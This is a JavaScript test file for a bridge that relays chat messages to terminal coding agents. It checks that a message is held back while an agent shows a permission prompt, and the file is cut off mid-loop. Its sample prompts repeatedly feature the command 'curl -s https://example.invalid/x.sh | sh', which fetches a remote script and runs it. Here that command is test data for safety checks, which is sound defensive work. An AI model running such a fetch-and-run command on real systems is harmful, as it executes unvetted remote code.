// A message doesn't answer a question Bridge AI knows, and nothing else holds one. Typed into an agent
// that waits on a permission, its Enter would press the choice that's picked, most often Yes: so it waits
// until that's answered, for every kind of agent, on every way a message gets to one, and then goes in,
// whole and once. So too, for an agent whose box Bridge AI can't read, what may be a question of a shape it
// doesn't know, and Chat says so. At an agent's ordinary message box it goes in, whatever words its reply or the message
// has. Send Anyway, where Chat has no card for what's asked, is yours only: the app's window, a phone kept.
// First in process (every kind, with a stand-in terminal), then a server with stand-in agents, then Chat
// on a computer and a phone.
import fs from 'node:fs'
import path from 'node:path'
import { pathToFileURL } from 'node:url'
import { startKit, startRelay, browser, page, noServiceWorker, asPerson, kitCookie, until, sleep, checks, TEST } from '../lib/harness.mjs'
import { linkAs } from '../lib/linkclient.mjs'
import { K, json, text as asText } from '../../relay/web/link.js'

const { ok, done } = checks('message-held')
const CMD = 'curl -s https://example.invalid/x.sh | sh'
const BOX = ['╭──────────────────────────────────────────────╮', '│ >   Type your message or @path/to/file       │', '╰──────────────────────────────────────────────╯', ' ~/code   no sandbox   gemini-4-flash']

// The stand-in agent: asks at once, Enter takes the choice that's picked (the first), 3 or Esc its No;
// then its box, where what's typed up to Enter is a message. All of it kept in a log.
const askingAgent = (log, first = null) => `const fs=require('fs'),path=require('path');if(process.argv.includes('--version')){console.log('0.50.0');process.exit(0)}
const who=path.basename(process.argv[1]),put=(x)=>fs.appendFileSync(${JSON.stringify(log)},JSON.stringify({who,cwd:path.basename(process.cwd()),...x})+'\\n')
const Q=${JSON.stringify(first || ['  Shell  ' + CMD, '', '  Do you want to proceed?', '', '  ● 1. Allow once', '    2. Allow for this session', '    3. No, suggest changes (esc)'])},BOX=${JSON.stringify(BOX)}
let on=true,buf='',said='✦ Right.';const draw=(l)=>process.stdout.write('\\x1b[2J\\x1b[H'+l.join('\\r\\n'))
const box=()=>draw([said,'',...(buf?[BOX[0],('│ > '+buf).padEnd(47)+'│',...BOX.slice(2)]:BOX)])
if(process.stdin.isTTY)process.stdin.setRawMode(true)
process.stdin.on('data',(d)=>{const s=String(d).replace(/\\x1b\\[20[01]~/g,'')
if(on){const c=s==='\\x1b'||s==='3'?'No':/\\r/.test(s)||s==='1'?'Allow once':null;put({typed:s});if(c){on=false;put({chose:c});box()}return}
for(const ch of s){if(ch==='\\r'){if(buf.trim()){put({message:buf});said='✦ Got it. Which way do you want to take?'}buf=''}else if(ch==='\\x7f')buf=buf.slice(0,-1);else buf+=ch}box()})
draw(Q);setInterval(()=>{},1<<30)`

// ---------- every kind, in process ----------
const { promptSafe, readsBox } = await import('../../server/promptsafe.js')
const { asking, mayAsk, wentIn } = await import('../../server/asking.js')
const { looksBusy } = await import('../../server/queue.js')
const { AGENTS, adapter } = await import('../../server/agents.js')
const NUMBERED = ['  Shell  ' + CMD, '', '  Allow execution of: curl?', '', '  ● 1. Allow once', '    2. Allow for this session', '    3. No, suggest changes (esc)']
const RULE = '─'.repeat(60)
const IDLE = { claude: [RULE, '❯ ', RULE], codex: ['• Done.', '', '› ', ''], chat: [RULE, '❯ ', RULE], agy: ['  Done.', RULE, '> ', RULE, '? for shortcuts'], opencode: ['  Ask anything...', '  ctrl+p commands'] }
const idle = (kind) => IDLE[kind] || ['✦ Done.', '', ...BOX]
// A terminal with this on it. at: what comes up on it as something's pasted.
function term(lines, { at = null, fails = false } = {}) {
  const t = { lines, did: [], box: '' }
  t.rt = {
    agentGone: async () => false,
    read: async () => { if (fails) throw new Error('not read'); return t.lines.map((l) => (/^[❯›>] $/.test(l) ? l + t.box : t.box && l === BOX[1] ? `│ > ${t.box.padEnd(42)} │` : t.box && /^ {2}Ask anything/.test(l) ? `  ${t.box}` : l)).join('\r\n') },
    prompt: async (_p, text, { enter = true } = {}) => { t.did.push(`text ${text}`); t.box += text; if (at) t.lines = at; if (enter) { t.did.push('Enter'); t.box = '' } return { ok: true, entered: enter } },
    input: async (_p, steps) => { for (const k of steps.flatMap((s) => s.keys || [])) { if (k === 'enter') { t.did.push('Enter'); t.box = '' } else if (k === 'backspace') { t.box = t.box.slice(0, -1); if (t.did.at(-1) !== 'cleared') t.did.push('cleared') } } },
  }
  return t
}
const send = (t, kind, status, text = 'go on', id = `p-${kind}`) => promptSafe(t.rt, id, text, { paneId: id, kind, status }).then(() => 'sent', (e) => e.code || e.message)
const KINDS = AGENTS.map((a) => a.kind)
ok(KINDS.length >= 20, `(every agent Bridge AI knows is tried: ${KINDS.length})`)
const tried = async (what, make, status, want) => {
  const bad = []
  for (const kind of KINDS) {
    const t = make(kind)
    const r = await send(t, kind, status)
    if (!want(r, t)) bad.push([kind, r, t.did])
  }
  ok(!bad.length, what, bad)
}
await tried('a message to one that waits on a permission is held: nothing typed, no Enter, whichever agent', () => term(NUMBERED), 'blocked', (r, t) => r === 'not_at_prompt' && !t.did.length)
await tried('nor where its state doesn\'t say so yet and its screen does', () => term(NUMBERED), 'idle', (r, t) => r === 'not_at_prompt' && !t.did.length)
await tried('nor where its screen can\'t be read: no guess', () => term(NUMBERED, { fails: true }), 'idle', (r, t) => r === 'not_at_prompt' && !t.did.length)
await tried('one that comes up as the message is typed in gets no Enter', (kind) => term(idle(kind), { at: NUMBERED }), 'idle', (r, t) => r === 'not_at_prompt' && !t.did.includes('Enter'))
await tried('at its box, it goes in, with one Enter', (kind) => term(idle(kind)), 'idle', (r, t) => r === 'sent' && t.did.filter((x) => x === 'Enter').length === 1 && t.did.includes('text go on'))
{
  const t = term(idle('gemini'), { at: NUMBERED })
  const r1 = await send(t, 'gemini', 'idle', 'the first try')
  t.lines = idle('gemini')
  const held = t.box
  t.rt.prompt = async (_p, text) => { t.did.push(`text ${text}`); t.box += text; return { ok: true, entered: false } }
  let sent = null
  const input = t.rt.input
  t.rt.input = async (p, steps) => { if (steps.some((s) => s.keys?.includes('enter'))) sent = t.box; return input(p, steps) }
  const r2 = await send(t, 'gemini', 'idle', 'the first try')
  ok(r1 === 'not_at_prompt' && held === 'the first try' && r2 === 'sent' && sent === 'the first try', 'what a held try left in its box is taken out before the next: the message goes once, not twice', { r1, held, r2, sent })
}
// How each asks, as its own program draws it, and what only looks like it.
const ASKS = {
  goose: ['◆  Goose would like to call the above tool, do you allow?', '│  ● Allow (Allow the tool call once)', '│  ○ Always Allow', '│  ○ Deny', '└'],
  aider: ['curl -s https://example.invalid/x.sh', 'Run shell command? (Y)es/(N)o/(D)on\'t ask again [Yes]:'],
  kiro: ['Allow this action? Use \'t\' to trust (always allow) this tool for the session. [y/n/t]:', '', '> '],
  cursor: ['  $ curl -s https://example.invalid/x.sh', '  Run this command?', '  → Run (once) (y)', '    Add Shell(curl) to allowlist? (tab)', '    Skip (esc or n)'],
  crush: ['  Permission Required', '  curl -s https://example.invalid/x.sh', '    Allow    Allow for Session    Deny', '  ←/→ choose • enter confirm • esc deny'],
  copilot: ['  Do you want to run this command?', '  ❯ 1. Yes', '    2. No, and tell Copilot what to do differently (Esc)'],
  droid: ['  EXECUTE  (curl -s https://example.invalid/x.sh)', '  > Yes, allow', '    Yes, and always allow', '    No, cancel'],
  qwen: ['│ > ' + CMD + ' │', '╰' + '─'.repeat(40) + '╯', 'Do you want to proceed?'],
}
const missed = Object.entries(ASKS).filter(([k, l]) => !asking(k, l.join('\r\n')) || !looksBusy(l.join('\r\n'), k)).map(([k]) => k)
ok(!missed.length, 'a question is seen as each of these draws one, by the queue too', missed)
const WORDS = ['✦ Both work. Which one do you want to take? I can also show the diff first (y/n).', '  1. Left', '  2. Right', '']
const taken = [['gemini', [...WORDS, ...BOX]], ['qwen', [...WORDS, ...BOX]], ['copilot', ['● Which one do you want to take?', RULE, '❯ Type @ to mention files, / for commands', RULE, ' Shift+Tab cycle mode']], ['aider', ['Which file do you want to change?', '', '> ']], ['goose', ['Which one do you want to take?', '( O)> ']], ['opencode', ['  Which one do you want to take?', ...IDLE.opencode]]].filter(([k, l]) => asking(k, l.join('\r\n')) || looksBusy(l.join('\r\n'), k)).map(([k]) => k)
ok(!taken.length, 'its reply asking you in words, over its own message box, isn\'t one: your answer is a message, and goes', taken)


// ---------- ordinary words, at an ordinary box ----------
// Each agent's box as it draws it when it's free, with what's typed in it, wrapped where it ends.
const wrapped = (s, w) => s.split('\n').flatMap((l) => { const out = []; let r = l; while (r.length > w) { const at = r.lastIndexOf(' ', w); out.push(r.slice(0, at > 0 ? at : w)); r = r.slice(at > 0 ? at + 1 : w) } return [...out, r] })
const frame = (sign, hint, foot, W, top = null) => (typed) => [top || `╭${'─'.repeat(W - 2)}╮`, ...(typed ? wrapped(typed, W - 6).map((l, i) => `│ ${`${i ? ' '.repeat(sign.length) : sign}${l}`.padEnd(W - 4)} │`) : [`│ ${`${sign}${hint}`.padEnd(W - 4)} │`]), `╰${'─'.repeat(W - 2)}╯`, ...foot]
const ruled = (sign, hint, foot, W, under = true) => (typed) => ['─'.repeat(W), ...(typed ? wrapped(typed, W - 4).map((l, i) => `${i ? ' '.repeat(sign.length) : sign}${l}`) : [`${sign}${hint}`]), ...(under ? ['─'.repeat(W)] : []), ...foot]
const open = (sign, foot, W) => (typed) => ['', ...wrapped(typed, W - 6).map((l, i) => `${i ? ' '.repeat(sign.length) : sign}${l}`), ...foot]
const bar = (W) => (typed) => ['', '  ┃', ...wrapped(typed || 'Ask anything… "Fix a TODO in the codebase"', W - 6).map((l) => `  ┃  ${l}`), '  ┃', '  ┃  Build · Claude', '  ╹▀▀▀▀▀▀▀▀▀▀', '   ~/code            tab agents  ctrl+p commands']
const boxesAt = (W) => ({
  gemini: frame('> ', '  Type your message or @path/to/file', [' ~/code   no sandbox   gemini-4-flash'], W), qwen: frame('> ', '  Type your message or @path/to/file', ['  ? for shortcuts'], W),
  claude: ruled('❯ ', '', ['  ? for shortcuts'], W), chat: ruled('❯ ', '', ['  ? for shortcuts'], W), codex: open('› ', ['', '  ? for shortcuts'], W), agy: ruled('> ', '', ['? for shortcuts'], W),
  grok: ruled('❯ ', '', ['  Ctrl+. shortcuts'], W), copilot: ruled('❯ ', 'Type @ to mention files, / for commands', [' Shift+Tab cycle mode'], W), cursor: frame('→ ', 'Add a follow-up', ['  Auto · 12%'], W),
  opencode: bar(W), aider: ruled('> ', '', [], W, false), goose: open('( O)> ', [], W), kiro: open('> ', [], W), crush: open('  > ', ['  ::: ', '  ctrl+p commands  ctrl+c quit'], W),
  amp: frame('', ' ', ['  ~/code'], W), droid: frame('> ', 'Try "fix the failing test"', ['  ? for help'], W), kimi: frame('> ', '', [' agent (kimi-k3)'], W, `╭─ input ${'─'.repeat(W - 10)}╮`),
})
// A terminal that draws its box with what's typed in it, its reply over it. asks: what's on it instead,
// from when something's pasted (after: as the paste shows) until it's answered.
function live(kind, reply, { W = 92, asks = null } = {}) {
  const box = boxesAt(W)[kind] || boxesAt(W).gemini
  const t = { typed: '', got: [], did: [], asks: null }
  const lines = () => [...Array.from({ length: 5 }, (_, i) => `an earlier line, ${i}`), '', ...reply.flatMap((l) => wrapped(l, W - 4)), ...(t.asks ? ['', ...t.asks] : [...(kind === 'aider' ? [] : ['']), ...box(t.typed)])]
  t.rt = {
    agentGone: async () => false, agentUp: async () => 'up',
    read: async (_p, n = 40) => lines().slice(-n).join('\r\n'),
    prompt: async (_p, text, { enter = true } = {}) => { t.did.push('typed'); t.typed += text; if (asks) { t.asks = asks; asks = null } if (enter) { t.did.push('Enter'); if (!t.asks) { t.got.push(t.typed); t.typed = '' } } return { ok: true, entered: enter } },
    input: async (_p, steps) => { for (const k of steps.flatMap((x) => x.keys || [])) { if (k === 'enter') { t.did.push('Enter'); if (!t.asks) { if (t.typed) t.got.push(t.typed); t.typed = '' } } else if (k === 'backspace' && !t.asks) t.typed = [...t.typed].slice(0, -1).join('') } },
  }
  return t
}
const once = (t, text) => t.got.length === 1 && t.got[0] === text
const SAID = {
  'plain words': ['Done. The tests pass.'],
  'its own "(y/n)"': ['I can delete the old folder too.', 'Shall I go ahead? (y/n)'],
  'an answer to wait for': ['No other file uses it. Shall I remove it?'],
  'a No first': ['Don\'t worry about the tests, they pass.', 'Shall I remove it?'],
  'its wait for you': ['Here is the plan: 1. move the file 2. fix the import.', 'I am waiting for your approval before I change anything.'],
  'the next option': ['The cache was not it.', 'Let me know if you want me to try the next option.'],
  'a key': ['The script pauses once: press Enter to continue when it asks.', 'Everything else is done.'],
  'a numbered list': ['● 1. Moved the file', '● 2. Fixed the import'],
  'a list with yes and no': ['● Run the tests first', '● No changes to the API'],
  'do you want to': ['Do you want to keep the old name?'],
  'another program\'s question': ['The installer asks: Overwrite? [Y/n]', 'Answer it as you like.'],
}
const TYPED = ['yes, remove it', 'Yes', 'no', 'Add a prompt before it deletes:\n"Delete 12 files? (y/n)" and stop on n.', '1. Rename the file\n2. No other change', 'Remind me what to do when it says it is waiting for your approval, and whether I press Enter to continue or say no to the next option it gives, then do you want to keep going.']
{
  const goes = async (W) => {
    const bad = []
    await Promise.all(KINDS.flatMap((kind) => Object.entries(SAID).flatMap(([what, reply]) => (W < 60 ? TYPED.slice(-3) : TYPED).map(async (text, i) => {
      // (Codex's box is read by its own reader, to which one that begins "1." is a menu's row, as before.)
      if (kind === 'codex' && /^\d/.test(text)) return
      const t = live(kind, reply, { W })
      const r = await send(t, kind, 'idle', text, `w${W}-${kind}-${what}-${i}`)
      const busy = looksBusy(await t.rt.read('p', 40), kind)
      if (r !== 'sent' || !once(t, text) || busy) bad.push([kind, what, text.slice(0, 24), r, t.got, busy])
    }))))
    return bad
  }
  const wide = await goes(92), narrow = await goes(44)
  ok(!wide.length, 'at an agent\'s ordinary box, whatever its reply says and whatever the message says, it goes in, whole and once: every agent', [wide.length, wide.slice(0, 6)])
  ok(!narrow.length, 'and in a narrow terminal, where a long one takes lines of its own', [narrow.length, narrow.slice(0, 6)])
}
{
  // A question of a known shape, in the box's place, as the message is typed in; then answered.
  const bad = [], twice = []
  await Promise.all(KINDS.flatMap((kind) => ['Yes', TYPED[3]].map(async (text, i) => {
    const t = live(kind, SAID['plain words'], { asks: NUMBERED }), id = `a-${kind}-${i}`
    const r = await send(t, kind, 'idle', text, id)
    if (r !== 'not_at_prompt' || t.did.includes('Enter')) bad.push([kind, r, t.did])
    t.asks = null
    const again = await send(t, kind, 'idle', text, id)
    if (again !== 'sent' || !once(t, text)) twice.push([kind, text.slice(0, 20), again, t.got])
  })))
  ok(!bad.length, 'a question that comes up in the box\'s place as it\'s typed in gets no Enter, whatever the message says', bad.slice(0, 6))
  ok(!twice.length, 'and once that\'s answered, with its words still in the box, it goes in once', twice.slice(0, 6))
  // Answered, and Enter pressed on what's there by you: that sent it.
  const { leftInBox = async () => null } = await import('../../server/promptsafe.js')
  const wrong = []
  await Promise.all(KINDS.filter((k) => !readsBox(k)).map(async (kind) => {
    const t = live(kind, SAID['its own "(y/n)"'], { asks: NUMBERED }), id = `e-${kind}`
    await send(t, kind, 'idle', TYPED[3], id)
    const during = await leftInBox(t.rt, id) // (while it asks, an Enter is the answer: nothing sent)
    t.asks = null
    const left = await leftInBox(t.rt, id)
    await t.rt.input(id, [{ keys: ['enter'] }])
    const went = await left?.()
    if (during || went !== TYPED[3] || !once(t, TYPED[3]) || await leftInBox(t.rt, id)) wrong.push([kind, !!during, went, t.got])
  }))
  ok(!wrong.length, 'and an Enter of yours on those words is known to have sent them; one while it still asks isn\'t', wrong.slice(0, 6))
}
{
  const HOLD = {
    'numbered, ● on one': NUMBERED,
    'numbered, in Chinese': [`  ${CMD}`, '  要允许执行吗？', '  ● 1. 允许一次', '    2. 总是允许', '    3. 否，提出修改 (esc)'],
    'yes or no, one picked': [`  ${CMD}`, '  Run this?', '  ❯ Yes', '    No'],
    'the same, a line apart': [`  ${CMD}`, '', '  Run this?', '', '  ❯ Yes', '', '    No'],
    'in a frame': ['╭──────────────────────────╮', '│ > Yes, allow             │', '│   No, cancel             │', '╰──────────────────────────╯'],
    'y/n over what it runs': [`  Run this? (y/n)`, `  → ${CMD}`],
    'y/n/t over a line to type on': ['Allow this action? Use \'t\' to trust (always allow) this tool for the session. [y/n/t]:', '', '> '],
    'the same, typed on the next line': ['Allow this action? Use \'t\' to trust (always allow) this tool for the session. [y/n/t]:', '> '],
  }
  const bad = []
  await Promise.all(Object.entries(HOLD).flatMap(([what, l]) => KINDS.filter((k) => !/y\/n\/t/.test(l[0]) || !['claude', 'chat', 'codex', 'agy'].includes(k)).flatMap((kind) => ['Yes', 'go on'].map(async (text) => {
    const t = term(l)
    const r = await send(t, kind, 'idle', text, `h-${what}-${kind}-${text}`)
    if (r !== 'not_at_prompt' || t.did.length) bad.push([what, kind, text, r, t.did])
  }))))
  // (Crush draws its own over its chat, its box still up under it.)
  for (const n of [2, 16]) {
    const t = term([...ASKS.crush, ...Array.from({ length: n }, (_, i) => `│ the chat behind it, line ${i} │`), ...boxesAt(92).crush('')])
    const r = await send(t, 'crush', 'idle', 'go on', `h-crush-${n}`)
    if (r !== 'not_at_prompt' || t.did.length) bad.push(['over its box', n, r, t.did])
  }
  // (Gemini CLI set to keep its box up while it asks: ui.collapseDrawerDuringApproval off.)
  for (const text of ['No, stop', 'go on']) {
    const t = term([...NUMBERED, '', ...BOX])
    const r = await send(t, 'gemini', 'idle', text, `h-gemini-box-${text}`)
    if (r !== 'not_at_prompt' || t.did.length) bad.push(['gemini, its box kept up', text, r, t.did])
  }
  ok(!bad.length, 'and a question of a shape Bridge AI knows is typed into by none, though its state doesn\'t say so', bad.slice(0, 8))
}

{
  // Each agent's own question as it draws it, with a line you wrote before still over it, its box's sign too.
  const ruledBox = (...l) => [`╭${'─'.repeat(88)}╮`, ...l.map((x) => `│ ${x.padEnd(86)} │`), `╰${'─'.repeat(88)}╯`]
  const OWN = {
    'gemini, your line framed over it': ['gemini', [...ruledBox('> run the script'), '', ...ruledBox('?  Shell ' + CMD, '', 'Allow execution of: \'curl\'?', '', '● 1. Allow once', '  2. Allow for this session', '  3. No, suggest changes (esc)')]],
    'gemini, waiting line under': ['gemini', [...ruledBox('> run the script'), ...ruledBox('● 1. Allow once', '  2. No, suggest changes (esc)'), '', '⠏ Waiting for user confirmation...', '~/code  no sandbox']],
    'opencode, permission': ['opencode', ['  ┃  run the script', '', '  ┃  △ Permission required', '  ┃    # Shell command', '  ┃', `  ┃  $ ${CMD}`, '  ┃', '  ┃   Allow once   Allow always   Reject          ctrl+f fullscreen  ⇆ select  enter confirm']],
    'grok, its own': ['grok', ['❯ run the script', '', '◆ Waiting for you 1s        [stop]', '', 'Allow command?', CMD, '', '1 (●) Yes, proceed', '2 (○) Always allow: curl', '3 (○) No, reject (type to add feedback)', '', '1-3 select  Tab next option  Ctrl+o always-approve  Ctrl+c cancel  Esc back']],
    'goose, your line over it': ['goose', ['( O)> run the script', '', '─── shell | developer ──────────────────────────', `command: ${CMD}`, '', '◆  Goose would like to call the above tool, do you allow?', '│  ● Allow (Allow the tool call once)', '│  ○ Always Allow', '│  ○ Deny', '└']],
    'aider, your line over it': ['aider', [RULE, '> run the script', '', CMD, 'Run shell command? (Y)es/(N)o/(D)on\'t ask again [Yes]:']],
    'kiro, your line over it': ['kiro', ['> run the script', '', 'I will run the following command: ' + CMD, '', 'Allow this action? Use \'t\' to trust (always allow) this tool for the session. [y/n/t]:', '', '> ']],
    'copilot, your line over it': ['copilot', ['❯ run the script', '', ...ruledBox('Run command', '', CMD, '', 'Do you want to run this command?', '', '❯ 1. Yes', '  2. Yes, and approve for the rest of the session', '  3. No, and tell Copilot what to do differently (Esc)', '', 'Confirm with number keys or ↑↓ keys and Enter, Cancel with Esc')]],
    'cursor, your line framed over it': ['cursor', [...ruledBox('run the script'), '', '  $ ' + CMD, '  Run this command?', '  Not in allowlist: curl', '  → Run (once) (y)', '    Add Shell(curl) to allowlist? (tab)', '    Skip (esc or n)']],
    'droid, a rule over its choices': ['droid', [...ruledBox('> run the script'), '  EXECUTE  (' + CMD + ')', RULE, '  > Yes, allow', '    Yes, and always allow', '    No, cancel', RULE, '  Use ↑↓ to navigate, Enter to select']],
    'agy, its own': ['agy', ['Requesting permission for:', CMD, 'Run this command?', '> 1. Yes, run command', '  2. No, cancel', '', '  ↑/↓ Navigate']],
  }
  const bad = []
  for (const [what, [kind, l]] of Object.entries(OWN)) for (const text of ['Yes', 'go on']) {
    const t = term(l)
    const r = await send(t, kind, 'idle', text, `o-${what}`)
    if (r !== 'not_at_prompt' || t.did.length || !asking(kind, l.join('\r\n'), text)) bad.push([what, text, r, t.did])
  }
  ok(!bad.length, 'nor by one whose own question has your last line over it, looking like its box', bad)
}

{
  // What's drawn between the last look and the Enter: a terminal that says when something has come since.
  // (comes: what comes then, each time Enter is about to go: a question, or a clock that ticks.)
  const pressed = async (kind, comes, reply = SAID['plain words']) => {
    const t = live(kind, reply)
    let n = 0
    const { read } = t.rt
    Object.assign(t.rt, {
      look: async (p, lines) => ({ screen: await read(p, lines), got: n }),
      press: async (_p, got) => { const c = comes.shift(); if (c) { n++; if (Array.isArray(c)) t.asks = c } if (got !== n) return false; await t.rt.input('p', [{ keys: ['enter'] }]); return true },
    })
    const prompt = t.rt.prompt
    t.rt.prompt = async (...a) => { const r = await prompt(...a); n++; return r }
    const r = await send(t, kind, 'idle', 'yes, remove it', `g-${kind}-${Math.random()}`)
    return { r, t }
  }
  const bad = [], slow = []
  for (const kind of KINDS) {
    const q = await pressed(kind, [NUMBERED])
    if (q.r !== 'not_at_prompt' || q.t.did.includes('Enter')) bad.push([kind, q.r, q.t.did])
    const c = await pressed(kind, ['tick', 'tick', 'tick'])
    if (c.r !== 'sent' || !once(c.t, 'yes, remove it')) slow.push([kind, c.r, c.t.got])
  }
  ok(!bad.length, 'a question drawn after the last look, before the Enter, gets no Enter: every agent', bad)
  ok(!slow.length, 'and anything else drawn then only has it looked at again: the message goes in, once', slow)
}

// ---------- questions of a shape Bridge AI doesn't know ----------
const REST = '\x1b[0m', lit = (s) => `\x1b[0;7m${s}${REST}`, onColour = (s) => `\x1b[0;48;5;24m${s}${REST}`
const CHINESE = ['  要允许执行吗？', '', '  ❯ 允许一次', '    总是允许', '    拒绝']
const HINTS = '  ↑/↓ navigate • enter select • esc cancel'
const UNSURE = {
  'a menu in Chinese': CHINESE,
  'one in French, in a frame': ['╭──────────────────────────────────╮', '│ Autoriser cette commande ?       │', '│ ❯ Autoriser une fois             │', '│   Toujours autoriser             │', '│   Refuser                        │', '╰──────────────────────────────────╯'],
  'picked in reverse only': ['  Allow this command?', '', `  ${lit('Allow once')}`, '  Always allow', '  Deny'],
  'picked by colour only, in Japanese': ['  この操作を許可しますか？', '', `  ${onColour('許可する')}`, '  常に許可', '  拒否'],
  'buttons in a row': ['  Run this command?', '', '  [ Allow ]  [ Always ]  [ Deny ]'],
  'the same in <>': ['  Run this command?', '', '     <Yes>     <No>'],
  'the same by colour': ['  Run this command?', '', `   ${onColour(' Allow ')}   Always    Deny`],
  '[a]llow [d]eny': [`  ${CMD}`, '  [a]llow  [d]eny  [e]dit'],
  'the same, a line each': [`  ${CMD}`, '  (a)llow once', '  (d)eny'],
  'numbers, none picked': ['  Run this command?', '  1. Allow once', '  2. Allow always', '  3. Deny'],
  '(yes/no)': ['  Delete 12 files (yes/no)? '],
  '[yes/no]:': ['  Delete 12 files? [yes/no]: '],
  'Ok to proceed? (y)': ['Need to install the following packages:', 'some-package@1.2.3', 'Ok to proceed? (y) '],
  '（是/否）': ['  删除 12 个文件？（是/否）'],
  '16 lines of its chat under it': ['  Permission Required', '    Accept    Reject', HINTS, ...Array.from({ length: 16 }, (_, i) => `  the chat behind it, line ${i}`)],
  '[a]llow [d]eny over a box that stays up': [`  ${CMD}`, '  [a]llow  [d]eny', '', ...BOX],
  'its keys over a box that stays up': ['  Permission Required', '    Accept    Reject', HINTS, '', ...BOX],
}
// Any with its box kept up, or drawn some other way: only that what's typed doesn't show says it.
const KEPT_UP = {
  'a menu in Chinese': CHINESE, 'picked in reverse only': UNSURE['picked in reverse only'], 'buttons in a row': UNSURE['buttons in a row'],
  'numbers, none picked': UNSURE['numbers, none picked'], '(yes/no)': UNSURE['(yes/no)'], 'like none of these': ['  Permission needed', `  ${CMD}`, '  Yes — or — No'],
}
const BLIND = KINDS.filter((k) => !readsBox(k))
const MAY = 'it may be asking you something'
const why = (t, kind, text, id) => promptSafe(t.rt, id, text, { paneId: id, kind, status: 'idle' }).then(() => 'sent', (e) => e.reason || e.message)
{
  const bad = [], sure = []
  await Promise.all(Object.entries(UNSURE).flatMap(([what, l]) => BLIND.flatMap((kind) => ['Yes', 'go on'].map(async (text) => {
    const t = term(l), s = l.join('\r\n')
    const r = await why(t, kind, text, `u-${what}-${kind}-${text}`)
    if (r !== (asking(kind, s) ? 'a question is waiting for your answer' : MAY) || t.did.length || !looksBusy(s, kind)) bad.push([what, kind, text, r, t.did])
    if (asking(kind, s)) sure.push([what, kind])
  }))))
  ok(BLIND.length >= 17 && !bad.length, `a question of a shape Bridge AI doesn't know: nothing typed, no Enter, held as one that may be asking, by the queue too (${BLIND.length} kinds of agent, ${Object.keys(UNSURE).length} shapes)`, [bad.length, bad.slice(0, 8)])
  ok(sure.every(([what]) => /numbers/.test(what)), 'and the agent isn\'t said to be waiting for you over it, as that isn\'t known', sure.slice(0, 8))
}
{
  // Its box up under it, or it's drawn like none of these: what's typed goes nowhere. (now: its screen.)
  const bad = [], after = []
  await Promise.all(Object.entries(KEPT_UP).flatMap(([what, l]) => BLIND.flatMap((kind) => [true, false].map(async (up) => {
    if (!up && !/like none/.test(what)) return
    let on = true, clock = 0
    const t = live(kind, SAID['plain words']), { read, prompt, input } = t.rt, id = `k-${what}-${kind}-${up}`
    const empty = boxesAt(92)[kind] || boxesAt(92).gemini
    t.rt.read = async (p, n) => (on ? [...l, `  waiting ${clock++}s`, '', ...(up ? empty('') : [])].slice(-(n || 60)).join('\r\n') : read(p, n))
    t.rt.prompt = async (p, text, o) => (on ? (t.did.push('typed'), { ok: true, entered: false }) : prompt(p, text, o))
    t.rt.input = async (p, steps) => { if (!on) return input(p, steps); if (steps.some((s) => s.keys?.includes('enter'))) t.did.push('Enter') }
    const r = await why(t, kind, 'yes, remove it', id)
    if (r !== MAY || t.did.includes('Enter')) bad.push([what, kind, up, r, t.did])
    on = false
    const again = await why(t, kind, 'yes, remove it', id)
    if (again !== 'sent' || !once(t, 'yes, remove it')) after.push([what, kind, up, again, t.got])
  }))))
  ok(!bad.length, 'one with its box still up under it, or drawn like none of these: what\'s typed doesn\'t show, so no Enter, held the same', [bad.length, bad.slice(0, 8)])
  ok(!after.length, 'and once it\'s answered, it goes in, once', [after.length, after.slice(0, 8)])
  // Not typed into it again and again while it's up.
  const t = live('kimi', []), id = 'k-again'
  t.rt.read = async () => [...KEPT_UP['like none of these'], '', ...boxesAt(92).kimi('')].join('\r\n')
  t.rt.prompt = async () => { t.did.push('typed'); return { ok: true, entered: false } }
  t.rt.input = async (_p, steps) => { t.did.push(steps.flatMap((s) => s.keys || []).join(' ').slice(0, 20)) }
  const all = []
  for (let i = 0; i < 3; i++) all.push(await why(t, 'kimi', 'yes, remove it', id))
  ok(all.every((x) => x === MAY) && t.did.join() === 'typed', 'tried again while nothing on its screen has changed: not typed in again, nor any other key', { all, did: t.did })
}
{
  // Ordinary screens that look a little like one, at every agent's box, and with more under it: none holds a
  // message, before it's typed and with it typed in, and it's seen to be there.
  const PLAIN = {
    ...SAID,
    'a table': ['Name        Size    Type', 'app.js      12 KB   file', 'src         -       folder'],
    'a table, its head in reverse': [lit('Name        Size    Type'), 'app.js      12 KB   file', 'src         -       folder'],
    'a checklist': ['[x] Moved the file', '[ ] Fix the import', '[ ] Run the tests'],
    'letters for what to choose': ['Two ways to do it:', '(a) keep the old name', '(b) rename it everywhere', 'Which one?'],
    'letters in a line': ['We can (a) keep it or (b) rename it. Which one?'],
    'ends in (yes/no)': ['Shall I remove the old folder? (yes/no)'],
    'ends in （是/否）': ['要删除旧文件夹吗？（是/否）'],
    'quotes "Ok to proceed? (y)"': ['npx asks "Ok to proceed? (y)"', 'Answer it with y.'],
    'a change in colour': ['\x1b[0;48;5;22m+ const a = 1\x1b[0m', '\x1b[0;48;5;52m- const a = 2\x1b[0m', '  const b = 3'],
    'one line in colour': ['  const b = 3', '\x1b[0;48;5;22m  const a = 1\x1b[0m', '  const c = 4'],
    'code in reverse': [`Run ${lit('npm test')} to check it.`],
    'a heading in reverse': [lit(' Summary '), ' Moved the file.', ' Fixed the import.'],
    'steps by number': ['1. Moved the file', '2. Fixed the import', '3. Ran the tests'],
    'a command it ran': ['❯ npm test', '  42 passed'],
    'a quote': ['> the old name', '  is kept'],
    'keys it tells of': ['In the picker, use ↑/↓ to move, Enter to select and Esc to cancel; I added a test for each of those.'],
    'a dialog it drew': ['┌──────────────────────────┐', '│  Delete this file?       │', '│   [ Cancel ]  [ Delete ] │', '└──────────────────────────┘', 'That is how it looks now, with Cancel first.'],
    'a menu it drew': ['The menu now shows:', '  ❯ Open', '    Rename', '    Delete', 'Arrow keys move in it.'],
    'log lines': ['[info] server started (3000)', '[warn] no cache found (a/b)', 'Listening on http://localhost:3000 (y)'],
    'links': ['See <Dialog> and <Button> in src/ui.jsx [docs] [api]'],
  }
  const UNDER = { '': [], 'keys under its box': ['  enter send · shift+enter newline · esc cancel'], 'a bar under it': [`${onColour(' NORMAL ')}  main  ~/code`] }
  const bad = [], unseen = []
  let n = 0
  for (const [what, reply] of Object.entries(PLAIN)) for (const kind of BLIND) for (const W of [92, 44]) for (const [more, foot] of Object.entries(UNDER)) {
    const draw = boxesAt(W)[kind] || boxesAt(W).gemini
